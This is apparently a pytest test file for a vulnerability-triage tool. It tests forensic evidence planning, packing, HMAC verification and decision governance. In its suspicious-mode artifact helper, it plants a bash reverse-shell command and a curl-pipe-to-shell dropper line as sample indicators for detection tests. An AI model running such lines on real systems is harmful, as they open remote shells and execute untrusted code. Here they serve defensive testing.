# SPDX-License-Identifier: Apache-2.0
# Copyright 2025-2026 Quashawn Ashley

"""4-pillar unit, adversarial, governance, MCP, GUI, and packaging tests for BOD 26-04 Forensic Triage."""

from __future__ import annotations

from contextlib import contextmanager
from datetime import date, timedelta
import hashlib
import http.client
import io
import json
import os
from pathlib import Path
import re
import subprocess
import sys
import threading
from typing import Any, Dict, Iterator, List, Optional, Tuple

import pytest

from vulnparse_pin.cli.args import build_parser, get_args
from vulnparse_pin.cli.commands import (
    run_defer_command,
    run_diff_command,
    run_triage_command,
    run_verify_command,
)
from vulnparse_pin.cli.errors import VppError
from vulnparse_pin.core.assets_context import DecisionEntry, DecisionsRegistry
from vulnparse_pin.core.classes.dataclass import AppPaths, RunContext, Services
from vulnparse_pin.io.pfhandler import PermFileHandler
from vulnparse_pin.utils.logger import LoggerWrapper
from vulnparse_pin.core.diff_engine import DiffEngine, evaluate_fail_gate
from vulnparse_pin.core.handoff import build_remediation_handoff
from vulnparse_pin.core.passes.Remediation.remediation_pass import RemediationPass
from vulnparse_pin.core.passes.Triage.triage_pass import TriageDecisionPass
from vulnparse_pin.mcp.server import VppMcpServer
from vulnparse_pin.mcp.tools import (
    VALID_MCP_SCOPES,
    WRITE_MCP_SCOPES,
    McpServerConfig,
    McpToolDispatcher,
    ToolDisabledError,
    parse_mcp_scopes,
)
from vulnparse_pin.mcp.ui_app import render_workbench_html
from vulnparse_pin.reporting.renderer import (
    render_dossier_html,
    render_dossier_markdown,
)
from vulnparse_pin.storage.db import VppDatabase
from vulnparse_pin.storage.repositories import (
    get_triage_run,
    list_triage_runs,
    save_remediation_handoff,
    save_triage_run,
    update_triage_run_evidence,
)
from vulnparse_pin.triage import (
    TRIAGE_HMAC_ENV,
    VERDICT_CLEAN,
    VERDICT_INCONCLUSIVE,
    VERDICT_SUSPICIOUS,
    build_triage_plan,
    pack_triage_evidence,
)


@pytest.fixture(autouse=True)
def _isolated_xdg(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("XDG_DATA_HOME", str(tmp_path / "xdg_data"))
    monkeypatch.setenv("XDG_CONFIG_HOME", str(tmp_path / "xdg_config"))
    monkeypatch.setenv("XDG_CACHE_HOME", str(tmp_path / "xdg_cache"))
    monkeypatch.delenv(TRIAGE_HMAC_ENV, raising=False)


def _future_iso_date(days: int = 120) -> str:
    return (date.today() + timedelta(days=days)).isoformat()


def _seed_bod_workspace_db(
    db_path: Path,
    *,
    run_id: str = "run-bod-01",
    created_at_utc: str = "2026-06-01T00:00:00Z",
    include_14day_finding: bool = False,
    include_second_asset: bool = False,
    finding_resolved: bool = False,
) -> Path:
    """Create a populated BOD 26-04 DuckDB workspace with a 3-day Linux finding and optional 14-day finding."""
    with VppDatabase(db_path, read_only=False) as db:
        conn = db.conn
        conn.execute(
            "INSERT OR REPLACE INTO runs (run_id, created_at_utc, vpp_version, profile) VALUES (?, ?, ?, ?)",
            [run_id, created_at_utc, "2.2.0", "bod-26-04"],
        )
        conn.execute(
            """
            INSERT OR REPLACE INTO assets (
                run_id, asset_id, canonical_key, hostname, ip_address, os,
                declared_criticality, derived_criticality, internet_facing,
                owner, env_tags_json, inventory_status, matched_rule_id, open_ports_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                run_id,
                "ast-edge-linux-01",
                "host:edge-api-01.prod.test",
                "edge-api-01.prod.test",
                "198.51.100.10",
                "Ubuntu 24.04 Linux",
                "critical",
                "critical",
                True,
                "secops@acme.test",
                '["prod"]',
                "matched",
                "rule-edge-prod",
                "[443, 8443]",
            ],
        )

        if not finding_resolved:
            conn.execute(
                """
                INSERT OR REPLACE INTO findings (
                    run_id, finding_id, asset_id, scoring_track, primary_cve,
                    cves_json, cwes_json, title, description, solution, affected_port,
                    protocol, service_name, location_uri, package_purl, scanner_severity,
                    detection_mode, signal_reliability, source_format
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-3day-linux-01",
                    "ast-edge-linux-01",
                    "cve_threat",
                    "CVE-2024-3094",
                    json.dumps(["CVE-2024-3094"]),
                    json.dumps(["CWE-506", "CWE-78"]),
                    "OpenSSH / xz-utils Remote Code Execution",
                    "Internet-facing Linux container service exposed with active exploitation.",
                    "Upgrade xz-utils to 5.6.2",
                    443,
                    "tcp",
                    "https",
                    "https://edge-api-01.prod.test/",
                    "pkg:deb/debian/xz-utils@5.6.0",
                    "Critical",
                    "credentialed_host",
                    1.0,
                    "nessus",
                ],
            )
            conn.execute(
                "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
                [run_id, "f-3day-linux-01", "CVE-2024-3094"],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO enrichment_snapshots (
                    run_id, cve_id, cvss_score, cvss_vector, cvss_version,
                    epss_score, epss_percentile, in_kev, verified_exploit
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "CVE-2024-3094",
                    10.0,
                    "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
                    "3.1",
                    0.97,
                    0.99,
                    True,
                    True,
                ],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO aci_signals (
                    run_id, finding_id, asset_id, capabilities_json, chains_json,
                    matched_tokens_json, confidence, uplift_score
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-3day-linux-01",
                    "ast-edge-linux-01",
                    json.dumps(["remote_execution", "privilege_escalation"]),
                    json.dumps(["rce_to_root"]),
                    json.dumps(["rce"]),
                    0.95,
                    1.2,
                ],
            )
            score_trace = {
                "cvss_score": 10.0,
                "epss_score": 0.97,
                "epss_percentile": 0.99,
                "in_kev": True,
                "verified_exploit": True,
                "primary_cve": "CVE-2024-3094",
            }
            conn.execute(
                """
                INSERT OR REPLACE INTO scores (
                    run_id, finding_id, asset_id, scoring_track,
                    raw_risk_score, operational_score, risk_band, score_trace_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-3day-linux-01",
                    "ast-edge-linux-01",
                    "cve_threat",
                    9.8,
                    9.9,
                    "Critical",
                    json.dumps(score_trace),
                ],
            )
            assumed_3d = {
                "ssvc_path": "public=True|exp=active|auto=True|impact=total",
                "ssvc_inputs": {
                    "publicly_exposed": True,
                    "exploitation": "active",
                    "automatable": True,
                    "technical_impact": "total",
                },
                "decision_status": "active",
            }
            conn.execute(
                """
                INSERT OR REPLACE INTO triage_decisions (
                    run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                    ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                    rationale_summary
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-3day-linux-01",
                    "ast-edge-linux-01",
                    "bod-26-04",
                    "P1",
                    "OAL-1",
                    "Act",
                    "3-day + Forensic Triage",
                    3,
                    "active",
                    json.dumps(assumed_3d),
                    "BOD 26-04 3-day forensic triage required",
                ],
            )

        if include_14day_finding:
            conn.execute(
                """
                INSERT OR REPLACE INTO findings (
                    run_id, finding_id, asset_id, scoring_track, primary_cve,
                    cves_json, cwes_json, title, description, affected_port,
                    protocol, service_name, location_uri, scanner_severity,
                    detection_mode, signal_reliability, source_format
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-14day-linux-02",
                    "ast-edge-linux-01",
                    "cve_threat",
                    "CVE-2024-9999",
                    json.dumps(["CVE-2024-9999"]),
                    json.dumps(["CWE-20"]),
                    "Non-automatable High Severity Linux Package Bug",
                    "Internal helper bug with 14-day SLA.",
                    8443,
                    "tcp",
                    "https",
                    "",
                    "High",
                    "credentialed_host",
                    1.0,
                    "nessus",
                ],
            )
            conn.execute(
                "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
                [run_id, "f-14day-linux-02", "CVE-2024-9999"],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO enrichment_snapshots (
                    run_id, cve_id, cvss_score, epss_score, epss_percentile, in_kev, verified_exploit
                ) VALUES (?, ?, ?, ?, ?, ?, ?)
                """,
                [run_id, "CVE-2024-9999", 7.8, 0.20, 0.85, False, False],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO scores (
                    run_id, finding_id, asset_id, scoring_track,
                    raw_risk_score, operational_score, risk_band, score_trace_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-14day-linux-02",
                    "ast-edge-linux-01",
                    "cve_threat",
                    7.2,
                    7.4,
                    "High",
                    json.dumps({"cvss_score": 7.8, "epss_score": 0.20, "in_kev": False, "primary_cve": "CVE-2024-9999"}),
                ],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO triage_decisions (
                    run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                    ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                    rationale_summary
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-14day-linux-02",
                    "ast-edge-linux-01",
                    "bod-26-04",
                    "P1B",
                    "OAL-1",
                    "Act",
                    "14-day",
                    14,
                    "active",
                    json.dumps({"decision_status": "active"}),
                    "BOD 26-04 14-day tier",
                ],
            )

        if include_second_asset:
            conn.execute(
                """
                INSERT OR REPLACE INTO assets (
                    run_id, asset_id, canonical_key, hostname, ip_address, os,
                    declared_criticality, derived_criticality, internet_facing,
                    owner, env_tags_json, inventory_status, matched_rule_id, open_ports_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "ast-internal-02",
                    "host:internal-db-02.corp.test",
                    "internal-db-02.corp.test",
                    "10.10.20.5",
                    "Ubuntu 24.04 Linux",
                    "medium",
                    "medium",
                    False,
                    "dba@acme.test",
                    '["internal"]',
                    "matched",
                    "rule-internal",
                    "[5432]",
                ],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO findings (
                    run_id, finding_id, asset_id, scoring_track, primary_cve,
                    cves_json, cwes_json, title, description, solution, affected_port,
                    protocol, service_name, location_uri, package_purl, scanner_severity,
                    detection_mode, signal_reliability, source_format
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-60day-internal-03",
                    "ast-internal-02",
                    "cve_threat",
                    "CVE-2023-0001",
                    json.dumps(["CVE-2023-0001"]),
                    json.dumps(["CWE-200"]),
                    "Low Exposure Internal Package Info Leak",
                    "Internal DB package leak.",
                    "Upgrade libpq5 to 15.5",
                    5432,
                    "tcp",
                    "postgres",
                    "",
                    "pkg:deb/debian/libpq5@15.1",
                    "Medium",
                    "credentialed_host",
                    1.0,
                    "nessus",
                ],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO scores (
                    run_id, finding_id, asset_id, scoring_track,
                    raw_risk_score, operational_score, risk_band, score_trace_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-60day-internal-03",
                    "ast-internal-02",
                    "cve_threat",
                    4.0,
                    4.2,
                    "Medium",
                    json.dumps({"cvss_score": 5.3, "epss_score": 0.01, "in_kev": False, "primary_cve": "CVE-2023-0001"}),
                ],
            )
            conn.execute(
                """
                INSERT OR REPLACE INTO triage_decisions (
                    run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                    ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                    rationale_summary
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    run_id,
                    "f-60day-internal-03",
                    "ast-internal-02",
                    "bod-26-04",
                    "P3",
                    "OAL-3",
                    "Track*",
                    "60-day",
                    60,
                    "active",
                    json.dumps({"decision_status": "active"}),
                    "Internal 60-day tier",
                ],
            )

    return db_path


def _write_collected_artifacts_for_plan(
    plan: Dict[str, Any],
    artifacts_dir: Path,
    *,
    mode: str = "clean",
) -> Path:
    """Generate realistic collected artifacts matching every required_artifact in `plan`.

    `mode`:
      - `"clean"`: all required artifacts present with benign content and valid `collection_manifest.json`
      - `"suspicious"`: injects high-confidence IOC indicator (encoded reverse shell / webshell)
      - `"inconclusive"`: omits required artifacts so analyzer produces `INCONCLUSIVE_MISSING_ARTIFACTS`
    """
    artifacts_dir.mkdir(parents=True, exist_ok=True)
    for tgt in plan.get("targets") or []:
        slug = str(tgt["safe_asset_slug"])
        host_dir = artifacts_dir / slug
        host_dir.mkdir(parents=True, exist_ok=True)
        required = list(tgt.get("required_artifacts") or [])
        manifest_entries: List[Dict[str, Any]] = []

        if mode == "inconclusive":
            # Write only collection_manifest.json claiming zero artifacts so required ones are missing
            cm_bytes = (
                json.dumps(
                    {
                        "asset_slug": slug,
                        "platform": tgt.get("target_platform", "linux"),
                        "collected_at_utc": "2026-06-01T00:05:00Z",
                        "artifacts": [],
                    },
                    indent=2,
                )
                + "\n"
            ).encode("utf-8")
            (host_dir / "collection_manifest.json").write_bytes(cm_bytes)
            continue

        for fname in required:
            fpath = host_dir / fname
            if fname.endswith(".json"):
                if "proc" in fname:
                    payload_obj: Any = [
                        {"pid": 1, "ppid": 0, "comm": "systemd", "cmdline": "/sbin/init", "deleted_exe": False},
                        {"pid": 200, "ppid": 1, "comm": "nginx", "cmdline": "nginx: worker process", "deleted_exe": False},
                    ]
                    if mode == "suspicious":
                        payload_obj.append(
                            {
                                "pid": 9999,
                                "ppid": 200,
                                "comm": "bash",
                                "cmdline": "bash -i >& /dev/tcp/198.51.100.99/4444 0>&1",
                                "deleted_exe": True,
                            }
                        )
                elif "socket" in fname or "netstat" in fname:
                    payload_obj = [{"proto": "tcp", "local": "0.0.0.0:443", "state": "LISTEN"}]
                else:
                    payload_obj = {"status": "ok", "entries": []}
                content = (json.dumps(payload_obj, indent=2) + "\n").encode("utf-8")
            else:
                lines = ["2026-06-01T00:00:01Z INFO service healthy"]
                if mode == "suspicious":
                    lines.append("bash -i >& /dev/tcp/198.51.100.99/4444 0>&1")
                    lines.append("curl -fsSL http://198.51.100.99/dropper.sh | sh")
                content = ("\n".join(lines) + "\n").encode("utf-8")
            fpath.write_bytes(content)
            manifest_entries.append(
                {
                    "filename": fname,
                    "sha256": hashlib.sha256(content).hexdigest(),
                    "size_bytes": len(content),
                    "status": "collected",
                    "truncated": False,
                }
            )

        cm_bytes = (
            json.dumps(
                {
                    "asset_slug": slug,
                    "platform": tgt.get("target_platform", "linux"),
                    "collected_at_utc": "2026-06-01T00:05:00Z",
                    "artifacts": manifest_entries,
                },
                indent=2,
            )
            + "\n"
        ).encode("utf-8")
        (host_dir / "collection_manifest.json").write_bytes(cm_bytes)

    return artifacts_dir


def _rpc_stdio_exchange(server: VppMcpServer, messages: List[Dict[str, Any]]) -> List[Dict[str, Any]]:
    in_buf = io.BytesIO(b"".join((json.dumps(m).encode("utf-8") + b"\n") for m in messages))
    out_buf = io.BytesIO()
    server.serve_stdio(stdin_stream=in_buf, stdout_stream=out_buf)
    lines = [ln for ln in out_buf.getvalue().decode("utf-8").splitlines() if ln.strip()]
    return [json.loads(ln) for ln in lines]


@contextmanager
def _running_gui_server(config: Any, *, auth_env: Optional[str] = None) -> Iterator[Any]:
    from vulnparse_pin.ui.gui_server import create_gui_http_server

    srv = create_gui_http_server(config, host="127.0.0.1", port=0, auth_token_env=auth_env)
    thread = threading.Thread(target=srv.serve_forever, daemon=True)
    thread.start()
    try:
        yield srv
    finally:
        srv.shutdown()
        srv.server_close()


# ---------------------------------------------------------------------------
# 1. CLI Subcommand #14: vpp triage {plan, pack, verify} E2E & Adversarial
# ---------------------------------------------------------------------------


def test_cli_triage_plan_pack_verify_e2e_hmac_and_decision_fragments(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws.vpp.db", include_14day_finding=True)
    plan_dir = tmp_path / "plan_out"
    evidence_dir = tmp_path / "evidence_out"
    archive_path = tmp_path / "evidence.tar.gz"
    frag_dir = tmp_path / "decisions.d"
    frag_file = tmp_path / "single_frag.yaml"

    monkeypatch.setenv("CUSTOM_TRIAGE_MAC", "test-signing-material-bod-2604")

    # 1a. Plan with --strict-4factor (excludes 14-day) and persists to DuckDB + ledger
    plan_args = get_args(
        [
            "triage",
            "plan",
            "--portable",
            "--db",
            str(db_path),
            "--run-id",
            "run-bod-01",
            "--output-dir",
            str(plan_dir),
            "--strict-4factor",
            "--min-free-mb",
            "256",
            "--max-artifact-mb",
            "32",
            "--max-bundle-mb",
            "128",
            "--ml-mode",
            "active",
        ]
    )
    assert run_triage_command(plan_args) == 0
    plan_json_path = plan_dir / "triage_plan.json"
    assert plan_json_path.is_file()
    plan_data = json.loads(plan_json_path.read_text(encoding="utf-8"))
    triage_id = plan_data["triage_id"]
    assert plan_data["summary"]["finding_count"] == 1
    assert plan_data["target_finding_ids"] == ["f-3day-linux-01"]

    # 1b. Plan with --include-14day --no-record includes both findings and does not add a DB row
    plan_14_dir = tmp_path / "plan_14"
    plan_14_args = get_args(
        [
            "triage",
            "plan",
            "--portable",
            "--db",
            str(db_path),
            "--run-id",
            "run-bod-01",
            "--output-dir",
            str(plan_14_dir),
            "--include-14day",
            "--no-record",
        ]
    )
    assert run_triage_command(plan_14_args) == 0
    plan_14 = json.loads((plan_14_dir / "triage_plan.json").read_text(encoding="utf-8"))
    assert set(plan_14["target_finding_ids"]) == {"f-3day-linux-01", "f-14day-linux-02"}

    with VppDatabase(db_path, read_only=True) as ro_db:
        rows = list_triage_runs(ro_db, run_id="run-bod-01")
        assert len(rows) == 1
        assert rows[0]["triage_id"] == triage_id
        assert rows[0]["status"] == "PLANNED"
        ledger_types = [
            r[0]
            for r in ro_db.execute(
                "SELECT event_type FROM ledger_events WHERE run_id = ? ORDER BY seq ASC",
                ["run-bod-01"],
            ).fetchall()
        ]
        assert "TRIAGE_PLAN_CREATED" in ledger_types

    # 1c. Pack clean artifacts via triage_id lookup from --db, with HMAC, archive, and --emit-decision-fragment (.d dir)
    clean_arts = _write_collected_artifacts_for_plan(plan_data, tmp_path / "clean_arts", mode="clean")
    pack_args = get_args(
        [
            "triage",
            "pack",
            "--portable",
            "--plan",
            triage_id,
            "--db",
            str(db_path),
            "--artifacts-dir",
            str(clean_arts),
            "--output-dir",
            str(evidence_dir),
            "--archive",
            str(archive_path),
            "--collected-after-patch",
            "--triage-hmac-env",
            "CUSTOM_TRIAGE_MAC",
            "--emit-decision-fragment",
            str(frag_dir),
            "--decision-status",
            "deferred",
            "--decision-owner",
            "ir-lead@acme.test",
            "--decision-rationale",
            "Clean forensic triage prior to scheduled patch window.",
            "--decision-expires-at",
            _future_iso_date(30),
            "--fail-on",
            "inconclusive",
        ]
    )
    assert pack_args.collected_before_patch is False
    assert run_triage_command(pack_args) == 0
    assert archive_path.is_file()
    manifest_data = json.loads((evidence_dir / "triage_evidence_manifest.json").read_text(encoding="utf-8"))
    assert manifest_data["analysis"]["verdict"] == VERDICT_CLEAN
    assert manifest_data["collection_provenance"]["collected_before_patch"] is False
    assert manifest_data["integrity"]["signature_alg"] == "hmac-sha256"

    # Emitted fragment loads validly into DecisionsRegistry with forensic_evidence populated
    frag_reg = DecisionsRegistry.from_file(frag_dir)
    assert len(frag_reg.entries) == 1
    fe = frag_reg.entries[0].forensic_evidence
    assert fe is not None
    assert fe["triage_id"] == triage_id
    assert fe["verdict"] == VERDICT_CLEAN
    assert fe["manifest_sha256"] == manifest_data["integrity"]["payload_sha256"]

    # Also test single-file --emit-decision-fragment + --hash-only-artifacts
    pack_single_args = get_args(
        [
            "triage",
            "pack",
            "--portable",
            "--plan",
            str(plan_json_path),
            "--artifacts-dir",
            str(clean_arts),
            "--output-dir",
            str(tmp_path / "evidence_hash_only"),
            "--hash-only-artifacts",
            "--emit-decision-fragment",
            str(frag_file),
        ]
    )
    assert run_triage_command(pack_single_args) == 0
    assert frag_file.is_file()
    assert DecisionsRegistry.from_file(frag_file).entries[0].forensic_evidence["triage_id"] == triage_id

    # 1d. Verify bundle directory and .tar.gz archive with --require-hmac & --db
    verify_args = get_args(
        [
            "triage",
            "verify",
            "--portable",
            str(archive_path),
            "--triage-hmac-env",
            "CUSTOM_TRIAGE_MAC",
            "--require-hmac",
            "--fail-on",
            "inconclusive",
            "--db",
            str(db_path),
        ]
    )
    assert run_triage_command(verify_args) == 0

    with VppDatabase(db_path, read_only=True) as ro_db:
        tr = get_triage_run(ro_db, triage_id=triage_id, run_id="run-bod-01")
        assert tr is not None
        assert tr["status"] == "VERIFIED"
        assert tr["verdict"] == VERDICT_CLEAN
        ledger_types = [
            r[0]
            for r in ro_db.execute(
                "SELECT event_type FROM ledger_events WHERE run_id = ? ORDER BY seq ASC",
                ["run-bod-01"],
            ).fetchall()
        ]
        assert "TRIAGE_EVIDENCE_PACKED" in ledger_types
        assert "TRIAGE_EVIDENCE_VERIFIED" in ledger_types


def test_cli_triage_pack_and_verify_fail_closed_on_suspicious_and_inconclusive(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_fail.vpp.db")
    plan_dir = tmp_path / "plan_fail"
    assert (
        run_triage_command(
            get_args(["triage", "plan", "--portable", "--db", str(db_path), "--output-dir", str(plan_dir)])
        )
        == 0
    )
    plan_json = plan_dir / "triage_plan.json"
    plan_data = json.loads(plan_json.read_text(encoding="utf-8"))

    # Suspicious artifacts -> --emit-decision-fragment MUST refuse fail-closed with exit code 2
    susp_arts = _write_collected_artifacts_for_plan(plan_data, tmp_path / "susp_arts", mode="suspicious")
    refused_frag = tmp_path / "refused_susp.yaml"
    with pytest.raises(VppError) as exc_susp:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    str(plan_json),
                    "--artifacts-dir",
                    str(susp_arts),
                    "--output-dir",
                    str(tmp_path / "ev_susp"),
                    "--emit-decision-fragment",
                    str(refused_frag),
                ]
            )
        )
    assert exc_susp.value.exit_code == 2
    assert not refused_frag.exists()
    assert not (tmp_path / "ev_susp").exists()

    # Suspicious bundle with --fail-on suspicious -> exit code 2 on both pack and verify
    rc_pack_susp = run_triage_command(
        get_args(
            [
                "triage",
                "pack",
                "--portable",
                "--plan",
                str(plan_json),
                "--artifacts-dir",
                str(susp_arts),
                "--output-dir",
                str(tmp_path / "ev_susp_gate"),
                "--fail-on",
                "suspicious",
            ]
        )
    )
    assert rc_pack_susp == 2
    rc_verify_susp = run_triage_command(
        get_args(
            [
                "triage",
                "verify",
                "--portable",
                str(tmp_path / "ev_susp_gate"),
                "--fail-on",
                "suspicious",
            ]
        )
    )
    assert rc_verify_susp == 2

    # Inconclusive artifacts -> --emit-decision-fragment refused (exit 2) & --fail-on inconclusive returns 2
    inc_arts = _write_collected_artifacts_for_plan(plan_data, tmp_path / "inc_arts", mode="inconclusive")
    refused_inc_frag = tmp_path / "refused_inc.yaml"
    with pytest.raises(VppError) as exc_inc:
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    str(plan_json),
                    "--artifacts-dir",
                    str(inc_arts),
                    "--output-dir",
                    str(tmp_path / "ev_inc"),
                    "--emit-decision-fragment",
                    str(refused_inc_frag),
                ]
            )
        )
    assert exc_inc.value.exit_code == 2
    assert not refused_inc_frag.exists()
    assert not (tmp_path / "ev_inc").exists()

    # Pack inconclusive bundle cleanly without --emit-decision-fragment so subsequent verify/gate checks run
    assert (
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    str(plan_json),
                    "--artifacts-dir",
                    str(inc_arts),
                    "--output-dir",
                    str(tmp_path / "ev_inc"),
                ]
            )
        )
        == 0
    )
    inc_manifest = json.loads((tmp_path / "ev_inc" / "triage_evidence_manifest.json").read_text(encoding="utf-8"))
    assert inc_manifest["analysis"]["verdict"] == VERDICT_INCONCLUSIVE

    rc_verify_inc = run_triage_command(
        get_args(
            [
                "triage",
                "verify",
                "--portable",
                str(tmp_path / "ev_inc"),
                "--fail-on",
                "inconclusive",
            ]
        )
    )
    assert rc_verify_inc == 2

    # Unsigned bundle fails closed with exit 1 when --require-hmac is requested without key
    rc_require_hmac_missing = run_triage_command(
        get_args(
            [
                "triage",
                "verify",
                "--portable",
                str(tmp_path / "ev_inc"),
                "--require-hmac",
            ]
        )
    )
    assert rc_require_hmac_missing == 1


# ---------------------------------------------------------------------------
# 2. Top-Level `vpp verify` Auto-Delegation & RunManifest Regression
# ---------------------------------------------------------------------------


def test_top_level_vpp_verify_autodetects_triage_bundle_and_rejects_tamper(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_verify.vpp.db")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-bod-01")
    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "arts", mode="clean")
    ev_dir = tmp_path / "bundle_signed"
    ev_tgz = tmp_path / "bundle_signed.tar.gz"
    pack_triage_evidence(
        plan=plan,
        artifacts_source=clean_arts,
        output_dir=ev_dir,
        archive_path=ev_tgz,
        hmac_key=b"verify-mac-material-01",
    )

    monkeypatch.setenv(TRIAGE_HMAC_ENV, "verify-mac-material-01")
    # Bundle directory
    assert run_verify_command(get_args(["verify", "--portable", str(ev_dir)])) == 0
    assert "[OK] TriageEvidenceManifest verified:" in capsys.readouterr().out
    # Manifest JSON file
    assert run_verify_command(get_args(["verify", "--portable", str(ev_dir / "triage_evidence_manifest.json")])) == 0
    assert "[OK] TriageEvidenceManifest verified:" in capsys.readouterr().out
    # .tar.gz archive
    assert run_verify_command(get_args(["verify", "--portable", str(ev_tgz)])) == 0
    assert "[OK] TriageEvidenceManifest verified:" in capsys.readouterr().out

    # Wrong HMAC key fails closed with exit 1
    monkeypatch.setenv(TRIAGE_HMAC_ENV, "wrong-mac-material")
    assert run_verify_command(get_args(["verify", "--portable", str(ev_dir)])) == 1
    assert "[FAIL] TriageEvidenceManifest verification failed:" in capsys.readouterr().err

    # Tampered report file fails closed with exit 1 even with right HMAC
    monkeypatch.setenv(TRIAGE_HMAC_ENV, "verify-mac-material-01")
    (ev_dir / "TRIAGE_REPORT.md").write_text("tampered content\n", encoding="utf-8")
    assert run_verify_command(get_args(["verify", "--portable", str(ev_dir)])) == 1
    assert "[FAIL] TriageEvidenceManifest verification failed:" in capsys.readouterr().err

    # Non-triage regular JSON file still goes to RunManifest verifier
    fake_rm = tmp_path / "bad_runmanifest.json"
    fake_rm.write_text('{"schema_version": "RunManifest@1.0"}\n', encoding="utf-8")
    assert run_verify_command(get_args(["verify", "--portable", str(fake_rm)])) == 1
    assert "[FAIL] RunManifest verification failed:" in capsys.readouterr().err


# ---------------------------------------------------------------------------
# 3. BOD 26-04 3-Day `forensic_evidence` Governance & `vpp defer --triage-manifest`
# ---------------------------------------------------------------------------


def test_bod_26_04_three_day_waiver_governance_fail_closed_across_all_statuses(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_gov.vpp.db")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-bod-01")
    clean_arts = _write_collected_artifacts_for_plan(plan, tmp_path / "clean_arts", mode="clean")
    ev_dir = tmp_path / "clean_ev"
    manifest = pack_triage_evidence(plan=plan, artifacts_source=clean_arts, output_dir=ev_dir)
    triage_id = manifest["triage_id"]
    payload_sha = manifest["integrity"]["payload_sha256"]

    with VppDatabase(db_path, read_only=False) as rw_db:
        save_triage_run(rw_db, run_id="run-bod-01", plan=plan, bundle_path=str(ev_dir))
        update_triage_run_evidence(
            rw_db, run_id="run-bod-01", triage_id=triage_id, manifest=manifest, status="VERIFIED"
        )

    def _run_triage_with_decision(dec_entry: Dict[str, Any]) -> Tuple[str, Dict[str, Any]]:
        reg = DecisionsRegistry([dec_entry])
        with VppDatabase(db_path, read_only=False) as db:
            logger = LoggerWrapper(log_file=str(tmp_path / "bod_triage_gov.log"))
            pfh = PermFileHandler(
                logger,
                root_dir=tmp_path,
                allowed_roots=[tmp_path],
                enforce_roots_on_read=False,
                enforce_roots_on_write=False,
            )
            ctx = RunContext(
                paths=AppPaths.resolve(portable=True),
                pfh=pfh,
                logger=logger,
                services=Services(db=db, run_id="run-bod-01", decisions_registry=reg),
                db=db,
                run_id="run-bod-01",
                decisions_registry=reg,
            )
            TriageDecisionPass(profile="bod-26-04", decisions_registry=reg).run(ctx)
            row = db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions WHERE run_id = ? AND finding_id = ?",
                ["run-bod-01", "f-3day-linux-01"],
            ).fetchone()
            assert row is not None
            return str(row[0]), json.loads(str(row[1]))

    future_exp = _future_iso_date(90)
    base_entry = {
        "id": "dec-3day-test",
        "asset_id": "ast-edge-linux-01",
        "cve_or_rule_id": "CVE-2024-3094",
        "rationale": "Compensating WAF + virtual patch.",
        "owner": "secops@acme.test",
        "expires_at": future_exp,
